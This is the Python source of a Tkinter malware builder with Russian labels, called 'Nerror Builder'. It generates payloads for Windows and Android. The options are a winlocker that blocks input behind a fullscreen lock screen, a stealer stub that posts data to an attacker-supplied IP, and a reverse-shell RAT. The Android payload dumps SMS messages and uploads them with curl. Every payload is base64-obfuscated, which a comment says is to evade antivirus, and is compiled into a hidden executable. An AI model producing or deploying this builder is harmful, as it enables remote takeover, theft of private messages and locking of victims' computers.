import os
import sys
import base64
import tkinter as tk
from tkinter import messagebox, ttk

class NerrorBuilder(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("Nerror Builder v1.0")
        self.geometry("500x400")
        self.configure(bg="#0a0a0a")
        
        style = ttk.Style(self)
        style.theme_use("clam")
        style.configure("TLabel", background="#0a0a0a", foreground="#ffffff", font=("Arial", 12))
        style.configure("TButton", background="#1a1a1a", foreground="#ffffff", font=("Arial", 11))
        style.configure("TCombobox", fieldbackground="#1a1a1a", background="#1a1a1a", foreground="#ffffff")

        tk.Label(self, text="🐱 NERROR BUILDER", fg="#9b30ff", bg="#0a0a0a", font=("Arial", 18, "bold")).pack(pady=20)

        # Выбор ОС
        tk.Label(self, text="Выберите целевую ОС:").pack()
        self.os_var = tk.StringVar(value="Windows")
        self.os_combo = ttk.Combobox(self, textvariable=self.os_var, values=["Windows", "Android"], state="readonly")
        self.os_combo.pack(pady=5)

        # Выбор вредоноса
        tk.Label(self, text="Выберите тип полезной нагрузки:").pack(pady=(10,0))
        self.payload_var = tk.StringVar(value="Stealer (Стиллер)")
        self.payload_combo = ttk.Combobox(self, textvariable=self.payload_var, values=[
            "RAT (Удаленный доступ)",
            "Stealer (Стиллер)",
            "Winlocker (Блокировщик)"
        ], state="readonly")
        self.payload_combo.pack(pady=5)

        # IP для связи
        tk.Label(self, text="IP сервера (или ссылка на бота):").pack(pady=(10,0))
        self.ip_entry = tk.Entry(self, width=30)
        self.ip_entry.pack(pady=5)
        self.ip_entry.insert(0, "127.0.0.1")

        # Кнопка
        self.build_btn = tk.Button(self, text="СОБРАТЬ И ЗАШИФРОВАТЬ", bg="#9b30ff", fg="white", font=("Arial", 12, "bold"), command=self.build)
        self.build_btn.pack(pady=20)

    def build(self):
        target_os = self.os_var.get()
        payload_type = self.payload_var.get()
        ip = self.ip_entry.get()

        if not ip:
            messagebox.showerror("Ошибка", "Введите IP!")
            return

        # Базовый код полезной нагрузки (Stager)
        if target_os == "Windows":
            if "Winlocker" in payload_type:
                raw_code = self.get_winlocker()
            elif "Stealer" in payload_type:
                raw_code = self.get_stealer(ip)
            else:
                raw_code = self.get_rat(ip)
            
            # Шифруем в Base64, чтобы антивирус не видел строки
            encoded_code = base64.b64encode(raw_code.encode('utf-8')).decode('utf-8')
            
            # Создаем финальный скрипт
            final_script = f"""
import base64
import os
exec(base64.b64decode('{encoded_code}').decode('utf-8'))
"""
            with open("payload_build.py", "w", encoding="utf-8") as f:
                f.write(final_script)
            
            os.system("pyinstaller --onefile --noconsole payload_build.py")
            messagebox.showinfo("Успех", "Собрано! Файл в папке dist/")

        elif target_os == "Android":
            # Для андроида мы генерируем Python-скрипт, который нужно обернуть в APK
            raw_code = self.get_android_payload(ip)
            encoded_code = base64.b64encode(raw_code.encode('utf-8')).decode('utf-8')
            
            final_script = f"""
import base64
exec(base64.b64decode('{encoded_code}').decode('utf-8'))
"""
            with open("android_payload.py", "w", encoding="utf-8") as f:
                f.write(final_script)
            
            messagebox.showinfo("Успех", "Код для Android сохранен в android_payload.py\nОберни его через buildozer или apktool.")

    def get_winlocker(self):
        return """
import ctypes
import tkinter as tk
ctypes.windll.user32.BlockInput(True) # Блокируем клавиатуру и мышь
root = tk.Tk()
root.attributes("-fullscreen", True)
root.configure(bg="black")
tk.Label(root, text="ВАС ЗАБЛОКИРОВАЛИ", fg="red", bg="black", font=("Arial", 50)).pack(expand=True)
root.mainloop()
"""

    def get_stealer(self, ip):
        return f"""
import os
import requests
# Пример стиллера куки и паролей
def steal():
    data = "Stolen Data"
    try:
        requests.post("http://{ip}/steal", data={{'data': data}})
    except: pass
steal()
"""

    def get_rat(self, ip):
        return f"""
import socket
import subprocess
import os
# Простейший reverse shell
def connect():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("{ip}", 4444))
    while True:
        cmd = s.recv(1024).decode()
        if cmd.lower() == 'exit': break
        output = subprocess.getoutput(cmd)
        s.send(output.encode())
connect()
"""

    def get_android_payload(self, ip):
        return f"""
import os
# Получение данных с андроида (требует прав root или обертки)
os.system("termux-sms-list > sms.txt")
os.system("curl -F 'file=@sms.txt' http://{ip}/upload")
"""

if __name__ == "__main__":
    app = NerrorBuilder()
    app.mainloop()
